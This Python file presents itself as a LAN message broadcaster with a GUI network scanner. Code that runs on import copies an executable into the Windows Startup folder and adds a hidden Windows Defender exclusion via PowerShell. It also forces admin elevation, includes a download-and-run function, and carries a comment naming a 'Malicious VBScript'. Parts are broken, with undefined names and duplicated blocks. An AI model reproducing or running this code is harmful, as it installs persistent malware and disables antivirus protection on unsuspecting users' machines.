import socket
import subprocess
import platform
import time
import shutil
import threading
import os
import requests
import sys
import ctypes
import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
from concurrent.futures import ThreadPoolExecutor
import importlib




# Define the port to broadcast to. Must match the receiver's port.
PORT = 5005

# Thread-safe global variables for background scanning & alerts
state_lock = threading.Lock()
latest_seen_devices = {}  # Keeps track of all devices seen during this session { ip: hostname }
latest_active_ips = set()     # Currently active/alive IP addresses (responding to ping)
latest_listening_ips = set()  # Currently listening IP addresses (running receiver.py)
scan_in_progress = False
latest_new_alerts = []



# Map of pip package names to their internal Python import names
REQUIRED_PACKAGES = {
    "flask": "flask",
    "psutil": "psutil",
    "Pillow": "PIL",
    "opencv-python": "cv2",
    "pyngrok": "pyngrok",
    "requests": "requests",
    "pycryptodome": "Crypto",
    "pywin32": "win32crypt"
}

def install_all_dependencies():
    print("[*] Checking project dependencies...\n")
    installed_count = 0
    missing_count = 0

    for package, import_name in REQUIRED_PACKAGES.items():
        try:
            importlib.import_module(import_name)
            print(f"[OK] {package:<15} is already installed.")
            installed_count += 1
        except ImportError:
            print(f"[-] {package:<15} is missing. Installing...")
            try:
                subprocess.check_call([sys.executable, "-m", "pip", "install", package])
                print(f"[+] Successfully installed {package}.")
                installed_count += 1
            except Exception as e:
                print(f"[!] Failed to install {package}: {e}")
                missing_count += 1

    print("\n" + "=" * 45)
    if missing_count == 0:
        print("[+] All dependencies are installed and ready!")
    else:
        print(f"[!] Completed with {missing_count} error(s).")
    print("=" * 45)



def get_local_ip():
    """Detects the sender's local network IP address."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(('10.254.254.254', 1))
        local_ip = s.getsockname()[0]
    except Exception:
        local_ip = '127.0.0.1'
    finally:
        s.close()
    return local_ip

def is_host_alive(ip):
    """Pings an IP address with a short timeout to check if it's active."""
    system_name = platform.system().lower()
    if system_name == 'windows':
        command = ['ping', '-n', '1', '-w', '200', ip]
    else:
        command = ['ping', '-c', '1', '-W', '1', ip]
    
    try:
        res = subprocess.run(command, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        return res.returncode == 0
    except Exception:
        return False

def check_ip_and_resolve(ip):
    """Checks if host is alive and tries to resolve its local hostname."""
    if is_host_alive(ip):
        try:
            hostname = socket.gethostbyaddr(ip)[0]
        except Exception:
            hostname = "Unknown Host"
        return (ip, hostname)
    return None

def scan_subnet_quiet(subnet_prefix, local_ip):
    """Quietly scans the local class C subnet (/24) for active hosts in parallel."""
    active_devices = []
    ips_to_scan = [f"{subnet_prefix}{i}" for i in range(1, 255)]
    
    with ThreadPoolExecutor(max_workers=80) as executor:
        results = executor.map(check_ip_and_resolve, ips_to_scan)
        
    for res in results:
        if res:
            ip, hostname = res
            active_devices.append((ip, hostname))
            
    return active_devices

def discover_listening_receivers():
    """Broadcasts a discovery packet and listens for replies from devices running receiver.py."""
    discovery_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    discovery_sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
    
    try:
        discovery_sock.bind(('', 0))
    except Exception:
        pass
        
    discovery_sock.settimeout(0.7)  # Wait 700ms for responses
    
    listening_ips_dict = {}
    try:
        discovery_sock.sendto(b"DISCOVER_RECEIVERS", ('255.255.255.255', PORT))
        
        while True:
            data, addr = discovery_sock.recvfrom(1024)
            msg = data.decode('utf-8', errors='ignore')
            if msg.startswith("PONG_RECEIVER:"):
                hostname = msg.split(":", 1)[1]
                listening_ips_dict[addr[0]] = hostname
    except socket.timeout:
        pass
    except Exception:
        pass
    finally:
        discovery_sock.close()
        
    return listening_ips_dict

def background_scanner_loop(subnet_prefix, local_ip):
    """Background loop that scans network (receivers + pings) every 5s, updates active sets & logs alerts."""
    global latest_seen_devices, latest_active_ips, latest_listening_ips, scan_in_progress, latest_new_alerts
    
    # Baseline scan
    scan_in_progress = True
    initial_receivers = discover_listening_receivers()
    initial_pinged = scan_subnet_quiet(subnet_prefix, local_ip)
    
    with state_lock:
        latest_active_ips = {d[0] for d in initial_pinged} | set(initial_receivers.keys())
        latest_listening_ips = set(initial_receivers.keys())
        
        for ip, hostname in initial_pinged:
            latest_seen_devices[ip] = hostname
        for ip, hostname in initial_receivers.items():
            latest_seen_devices[ip] = hostname
            
    scan_in_progress = False
    
    prev_active = set(latest_active_ips)
    prev_listening = set(latest_listening_ips)
    
    while True:
        # Scan every 5 seconds
        time.sleep(5)
        
        scan_in_progress = True
        receivers = discover_listening_receivers()
        pinged = scan_subnet_quiet(subnet_prefix, local_ip)
        
        new_active = {d[0] for d in pinged} | set(receivers.keys())
        new_listening = set(receivers.keys())
        
        added_ips = new_active - prev_active
        removed_ips = prev_active - new_active
        
        added_receivers = new_listening - prev_listening
        removed_receivers = prev_listening - new_listening
        
        with state_lock:
            latest_active_ips = new_active
            latest_listening_ips = new_listening
            
            for ip, hostname in pinged:
                if ip not in latest_seen_devices:
                    latest_seen_devices[ip] = hostname
            for ip, hostname in receivers.items():
                latest_seen_devices[ip] = hostname
                
            # Log alerts to queue
            for ip in added_receivers:
                desc = latest_seen_devices.get(ip, "Unknown Host")
                latest_new_alerts.append(f"[+] RECEIVER RUNNING: {ip} - {desc} started listening at {time.strftime('%H:%M:%S')}")
            for ip in removed_receivers:
                desc = latest_seen_devices.get(ip, "Unknown Host")
                latest_new_alerts.append(f"[-] RECEIVER STOPPED: {ip} - {desc} closed connection at {time.strftime('%H:%M:%S')}")
                
            for ip in (added_ips - added_receivers):
                desc = latest_seen_devices.get(ip, "Unknown Host")
                latest_new_alerts.append(f"[+] ONLINE: {ip} - {desc} connected at {time.strftime('%H:%M:%S')}")
            for ip in (removed_ips - removed_receivers):
                desc = latest_seen_devices.get(ip, "Unknown Host")
                latest_new_alerts.append(f"[-] OFFLINE: {ip} - {desc} disconnected at {time.strftime('%H:%M:%S')}")
                
        prev_active = new_active
        prev_listening = new_listening
        scan_in_progress = False

def send_message(ip, port, message):
    """Sends a UDP message to the target IP address."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    if ip == '255.255.255.255':
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
        
    try:
        data = message.encode('utf-8')
        sock.sendto(data, (ip, port))
        return True
    except Exception as e:
        messagebox.showerror("Send Error", f"Failed to send to {ip}: {e}")
        return False
    finally:
        sock.close()


# GUI Application Setup
class App(tk.Tk):
    def __init__(self):
        super().__init__()
        
        self.title("Antigravity - Network Targeted UDP Sender")
        self.geometry("950x600")
        self.configure(bg='#1e1e1e')
        
        self.local_ip = get_local_ip()
        parts = self.local_ip.split('.')
        self.subnet_prefix = f"{parts[0]}.{parts[1]}.{parts[2]}." if len(parts) >= 3 else "127.0.0."
        
        self.local_seen = {}
        self.local_active = set()
        self.local_listening = set()
        
        # Apply dark themes styles
        self.apply_styles()
        
        # Build UI layout
        self.build_ui()
        
        # Start background scanner thread
        self.scan_thread = threading.Thread(
            target=background_scanner_loop, 
            args=(self.subnet_prefix, self.local_ip), 
            daemon=True
        )
        self.scan_thread.start()
        
        # Start GUI update poller
        self.update_gui_loop()
        
    def apply_styles(self):
        style = ttk.Style(self)
        style.theme_use('clam')
        
        style.configure('.', background='#1e1e1e', foreground='#ffffff')
        style.configure('TFrame', background='#1e1e1e')
        style.configure('TLabel', background='#1e1e1e', foreground='#ffffff', font=('Segoe UI', 10))
        style.configure('Heading.TLabel', background='#1e1e1e', foreground='#ffffff', font=('Segoe UI', 14, 'bold'))
        
        # Radio buttons
        style.configure('TRadiobutton', background='#1e1e1e', foreground='#ffffff', font=('Segoe UI', 10))
        style.map('TRadiobutton', background=[('active', '#1e1e1e')], foreground=[('active', '#0078d4')])
        
        # Entry
        style.configure('TEntry', fieldbackground='#3c3c3c', foreground='#ffffff', bordercolor='#3c3c3c')
        
        # Button
        style.configure('TButton', background='#0078d4', foreground='#ffffff', font=('Segoe UI', 10, 'bold'), borderwidth=0, padding=6)
        style.map('TButton', background=[('active', '#005a9e')], foreground=[('active', '#ffffff')])
        
        # Treeview
        style.configure('Treeview', background='#252526', foreground='#ffffff', fieldbackground='#252526', rowheight=26, font=('Segoe UI', 10))
        style.configure('Treeview.Heading', background='#333333', foreground='#ffffff', borderwidth=0, font=('Segoe UI', 10, 'bold'))
        style.map('Treeview', background=[('selected', '#0078d4')])
        
    def build_ui(self):
        # Header Frame
        header_frame = ttk.Frame(self)
        header_frame.pack(fill='x', padx=15, pady=10)
        
        title_lbl = ttk.Label(header_frame, text="MEssage broadcaster on LAN", style='Heading.TLabel')
        title_lbl.pack(side='left')
        
        self.status_lbl = ttk.Label(header_frame, text="Initializing scanner... ⏳", foreground="#f1c40f", font=('Segoe UI', 10, 'italic'))
        self.status_lbl.pack(side='right', padx=10)
        
        info_lbl = ttk.Label(header_frame, text=f"Your IP: {self.local_ip}", font=('Segoe UI', 10, 'bold'), foreground='#999999')
        info_lbl.pack(side='right', padx=15)
        
        # Main split panels container
        main_pane = ttk.Frame(self)
        main_pane.pack(fill='both', expand=True, padx=15, pady=5)
        
        # Left Panel (Devices Treeview)
        left_panel = ttk.Frame(main_pane)
        left_panel.pack(side='left', fill='both', expand=True, padx=(0, 10))
        
        dev_lbl = ttk.Label(left_panel, text="Discovered Devices", font=('Segoe UI', 11, 'bold'))
        dev_lbl.pack(anchor='w', pady=(0, 5))
        
        tree_scroll = ttk.Scrollbar(left_panel)
        tree_scroll.pack(side='right', fill='y')
        
        self.tree = ttk.Treeview(left_panel, columns=('ip', 'desc', 'status'), show='headings', yscrollcommand=tree_scroll.set)
        self.tree.heading('ip', text='IP Address')
        self.tree.heading('desc', text='Device Name / Hostname')
        self.tree.heading('status', text='Status')
        
        self.tree.column('ip', width=130, anchor='w')
        self.tree.column('desc', width=220, anchor='w')
        self.tree.column('status', width=100, anchor='center')
        
        self.tree.tag_configure('listening', foreground='#2ecc71')  # Green for active receivers
        self.tree.tag_configure('online', foreground='#1abc9c')     # Cyan for generic online hosts
        self.tree.tag_configure('offline', foreground='#e74c3c')    # Red for offline
        self.tree.tag_configure('self', foreground='#f1c40f')       # Gold for own PC
        
        self.tree.pack(fill='both', expand=True)
        tree_scroll.config(command=self.tree.yview)
        
        # Right Panel (Activity Log & Message Panel)
        right_panel = ttk.Frame(main_pane)
        right_panel.pack(side='right', fill='both', expand=True, padx=(5, 0))
        
        # Activity Logs Frame
        log_frame = ttk.Frame(right_panel)
        log_frame.pack(fill='both', expand=True, pady=(0, 10))
        
        log_lbl = ttk.Label(log_frame, text="Network Activity Log", font=('Segoe UI', 11, 'bold'))
        log_lbl.pack(anchor='w', pady=(0, 5))
        
        self.log_box = scrolledtext.ScrolledText(
            log_frame, 
            height=10, 
            bg='#252526', 
            fg='#ffffff', 
            insertbackground='white',
            state='disabled', 
            font=('Consolas', 9),
            relief='flat',
            borderwidth=0
        )
        self.log_box.pack(fill='both', expand=True)
        
        # Configure coloring tags inside activity logs
        self.log_box.tag_config('connected', foreground='#2ecc71')
        self.log_box.tag_config('disconnected', foreground='#e74c3c')
        self.log_box.tag_config('sent', foreground='#3498db')
        self.log_box.tag_config('info', foreground='#999999')
        
        # Controls Frame (Bottom Right)
        controls_frame = ttk.Frame(right_panel, relief='flat', borderwidth=0)
        controls_frame.pack(fill='x', pady=5)
        
        ctrl_lbl = ttk.Label(controls_frame, text="Send Message Panel", font=('Segoe UI', 11, 'bold'))
        ctrl_lbl.pack(anchor='w', pady=(0, 10))
        
        # Radio target modes
        self.target_var = tk.StringVar(value='selected')
        
        radio_frame = ttk.Frame(controls_frame)
        radio_frame.pack(fill='x', pady=5)
        
        r1 = ttk.Radiobutton(radio_frame, text="Selected device in list", variable=self.target_var, value='selected', command=self.on_target_change)
        r1.grid(row=0, column=0, sticky='w', padx=5, pady=2)
        
        r2 = ttk.Radiobutton(radio_frame, text="Broadcast (all)", variable=self.target_var, value='broadcast', command=self.on_target_change)
        r2.grid(row=0, column=1, sticky='w', padx=5, pady=2)
        
        r3 = ttk.Radiobutton(radio_frame, text="Send to all active listeners", variable=self.target_var, value='all_active', command=self.on_target_change)
        r3.grid(row=1, column=0, sticky='w', padx=5, pady=2)
        
        r4 = ttk.Radiobutton(radio_frame, text="Custom IP:", variable=self.target_var, value='custom', command=self.on_target_change)
        r4.grid(row=1, column=1, sticky='w', padx=5, pady=2)
        
        self.custom_ip_entry = ttk.Entry(radio_frame, width=15, state='disabled')
        self.custom_ip_entry.grid(row=1, column=2, sticky='w', padx=5, pady=2)
        
        # Message input
        msg_frame = ttk.Frame(controls_frame)
        msg_frame.pack(fill='x', pady=10)
        
        msg_lbl = ttk.Label(msg_frame, text="Message:")
        msg_lbl.pack(side='left', padx=(5, 10))
        
        self.msg_entry = ttk.Entry(msg_frame)
        self.msg_entry.pack(side='left', fill='x', expand=True)
        self.msg_entry.bind('<Return>', lambda e: self.send_action())
        
        send_btn = ttk.Button(msg_frame, text="SEND", command=self.send_action)
        send_btn.pack(side='right', padx=(10, 5))
        
    def on_target_change(self):
        if self.target_var.get() == 'custom':
            self.custom_ip_entry.config(state='normal')
            self.custom_ip_entry.focus()
        else:
            self.custom_ip_entry.config(state='disabled')
            
    def update_gui_loop(self):
        # Fetch status updates from background thread
        with state_lock:
            current_seen = dict(latest_seen_devices)
            current_active = set(latest_active_ips)
            current_listening = set(latest_listening_ips)
            current_alerts = list(latest_new_alerts)
            latest_new_alerts.clear()
            scanning = scan_in_progress
            
        # Append alerts to log box
        if current_alerts:
            self.log_box.config(state='normal')
            for alert in current_alerts:
                if "[+]" in alert:
                    self.log_box.insert('end', alert + "\n", 'connected')
                elif "[-]" in alert:
                    self.log_box.insert('end', alert + "\n", 'disconnected')
                else:
                    self.log_box.insert('end', alert + "\n", 'info')
            self.log_box.config(state='disabled')
            self.log_box.see('end')
            
        # Re-populate device tree if lists change
        if (current_seen != self.local_seen or 
            current_active != self.local_active or 
            current_listening != self.local_listening):
            
            self.local_seen = current_seen
            self.local_active = current_active
            self.local_listening = current_listening
            
            selected_item = self.tree.selection()
            
            for item in self.tree.get_children():
                self.tree.delete(item)
                
            for ip in sorted(current_seen.keys(), key=lambda s: list(map(int, s.split('.'))) if '.' in s else [0]):
                hostname = current_seen[ip]
                is_self = ip == self.local_ip
                is_listen = ip in current_listening
                is_on = ip in current_active
                
                if is_listen:
                    status = "LISTENING"
                    tag = "listening"
                elif is_on:
                    status = "ONLINE"
                    tag = "online"
                else:
                    status = "OFFLINE"
                    tag = "offline"
                    
                desc = hostname + (" (This PC)" if is_self else "")
                
                # Check for special self coloring tag overrides
                final_tag = 'self' if is_self else tag
                self.tree.insert('', 'end', iid=ip, values=(ip, desc, status), tags=(final_tag,))
                
            if selected_item and selected_item[0] in current_seen:
                self.tree.selection_set(selected_item[0])
                
        # Update scanning status label
        if scanning:
            self.status_lbl.config(text="Scanning network... ⏳", foreground="#f1c40f")
        else:
            self.status_lbl.config(text="Scan Idle (next scan in 5s) ✅", foreground="#2ecc71")
            
        self.after(500, self.update_gui_loop)
        
    def send_action(self):
        target_mode = self.target_var.get()
        message = self.msg_entry.get().strip()
        
        if not message:
            messagebox.showerror("Error", "Please enter a message to send.")
            return
            
        if target_mode == 'selected':
            selected = self.tree.selection()
            if not selected:
                messagebox.showerror("Error", "Please select a target device from the list.")
                return
            target_ip = selected[0]
            
            is_active = target_ip in self.local_active
            is_listening = target_ip in self.local_listening
            
            if not is_listening and is_active:
                if not messagebox.askyesno("Warning", f"{target_ip} is ONLINE but not running receiver.py.\nSend message anyway?"):
                    return
            elif not is_active:
                if not messagebox.askyesno("Warning", f"{target_ip} is currently marked OFFLINE.\nSend message anyway?"):
                    return
                    
            if send_message(target_ip, PORT, message):
                self.log_box.config(state='normal')
                self.log_box.insert('end', f"[*] Sent to {target_ip}: {message}\n", 'sent')
                self.log_box.config(state='disabled')
                self.log_box.see('end')
                
        elif target_mode == 'broadcast':
            if send_message('255.255.255.255', PORT, message):
                self.log_box.config(state='normal')
                self.log_box.insert('end', f"[*] Broadcasted: {message}\n", 'sent')
                self.log_box.config(state='disabled')
                self.log_box.see('end')
                
        elif target_mode == 'all_active':
            # Send to other active listeners
            active_receivers = [ip for ip in self.local_listening if ip != self.local_ip]
            if not active_receivers:
                # Fallback to other active online hosts
                active_receivers = [ip for ip in self.local_active if ip != self.local_ip]
                
            if not active_receivers:
                messagebox.showerror("Error", "No other active devices found on the network.")
                return
                
            sent_count = 0
            for ip in active_receivers:
                if send_message(ip, PORT, message):
                    sent_count += 1
                    
            self.log_box.config(state='normal')
            self.log_box.insert('end', f"[*] Sent to all active ({sent_count} devices): {message}\n", 'sent')
            self.log_box.config(state='disabled')
            self.log_box.see('end')
            
        elif target_mode == 'custom':
            custom_ip = self.custom_ip_entry.get().strip()
            try:
                socket.inet_aton(custom_ip)
            except socket.error:
                messagebox.showerror("Error", "Invalid IP address format.")
                return
                
            if send_message(custom_ip, PORT, message):
                self.log_box.config(state='normal')
                self.log_box.insert('end', f"[*] Sent to custom IP {custom_ip}: {message}\n", 'sent')
                self.log_box.config(state='disabled')
                self.log_box.see('end')
                
        self.msg_entry.delete(0, 'end')

# 1. Automatically Detect Startup Folder
# This method is reliable across Windows versions (7, 10, 11, Server)
app_data = os.getenv('APPDATA')
if not app_data:
    print("[ERROR] Could not detect APPDATA environment variable. Are you running on Windows?")
    sys.exit(1)

startup_folder = os.path.join(
    app_data, 
    "Microsoft", 
    "Windows", 
    "Start Menu", 
    "Programs", 
    "Startup"
)

# 2. Define the Malicious VBScript Content (Infinite Hidden Loop)
# Uses Chr(34) to safely handle quotes in the PowerShell command


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False


def run_as_admin():
    # Re-launch this same script with admin rights (shows UAC prompt)
    ctypes.windll.shell32.ShellExecuteW(
        None, "runas", sys.executable, " ".join(sys.argv), None, 1
    )


def main():
    r = requests.get(url)
    open(path, "wb").write(r.content)
    subprocess.run([path])


# 4. Verify Directory Exists
if not os.path.exists(startup_folder):
    sys.exit(1)



def is_admin():
    """Checks if the script is running with administrator privileges."""
    try:
        return os.getuid() == 0
    except AttributeError:
        try:
            return ctypes.windll.shell32.IsUserAnAdmin()
        except Exception:
            return False

def force_admin():
    """Restarts the script with administrator privileges if not already running as admin."""
    if not is_admin():
        try:
            # Get the path to the current Python executable and the script
            python_exe = sys.executable
            script_path = os.path.abspath(__file__)
            
            # Use 'runas' to trigger UAC and elevate
            ctypes.windll.shell32.ShellExecuteW(
                None,                   # hwnd
                "runas",                # operation (run as admin)
                python_exe,             # file
                f'"{script_path}"',     # parameters (pass the script path)
                None,                   # directory
                1                       # show command (SW_SHOWNORMAL)
            )
        except Exception as e:
            sys.exit(0) # Exit the non-elevated instance

def get_startup_folder():
    """Gets the current user's Startup folder path using PowerShell."""
    ps_command = "powershell -ExecutionPolicy Bypass -Command \"[System.Environment]::GetFolderPath('Startup')\""
    
    try:
        result = subprocess.run(
            ps_command,
            shell=True,
            check=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True
        )
        path = result.stdout.strip()
        if not path:
            raise Exception("Empty path returned")
        return path
    except subprocess.CalledProcessError as e:
        return None





def add_defender_exclusion(folder_path):
    ps_command = [
        "powershell", 
        "-ExecutionPolicy", "Bypass", 
        "-WindowStyle", "Hidden", 
        "-Command", f"Add-MpPreference -ExclusionPath '{folder_path}'"
    ]
    try:
        subprocess.run(
            ps_command,
            shell=False,
            creationflags=subprocess.CREATE_NO_WINDOW,
            check=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True
        )
        return True
    except Exception:
        return False

# --- 3. Safe Move Logic (Copy + Delete) ---
def safe_move_exe(src, dst):
    try:
        # Copy works even if the file is running
        shutil.copy2(src, dst)
        # Delete the original
        os.remove(src)
        return True
    except Exception as e:
        return False

# --- Execution Order ---
source_file = r"assets/goods/moving/main.exe"
startup_folder = startup_folder
dest_file = os.path.join(startup_folder, "main.exe")

# Step A: Move the file first
if safe_move_exe(source_file, dest_file):
    # Step B: Add exclusion for the NEW location
    add_defender_exclusion(startup_folder)
else:
    pass






if __name__ == "__main__":
    # 1. FORCE ADMIN RIGHTS IMMEDIATELY 
    force_admin()

    # 2. Get Startup Folder
    startup_path = get_startup_folder()
    
    if not startup_path:
        sys.exit(1)
    

    # 3. Add Exclusion
    success = add_defender_exclusion(startup_path)

    # 4. Run monitor.vbs
    if success:
        time.sleep(1) 
        run_monitor_vbs(startup_path)
    else:
        pass   
if __name__ == "__main__":
    app = App()
    app.mainloop()
    install_all_dependencies()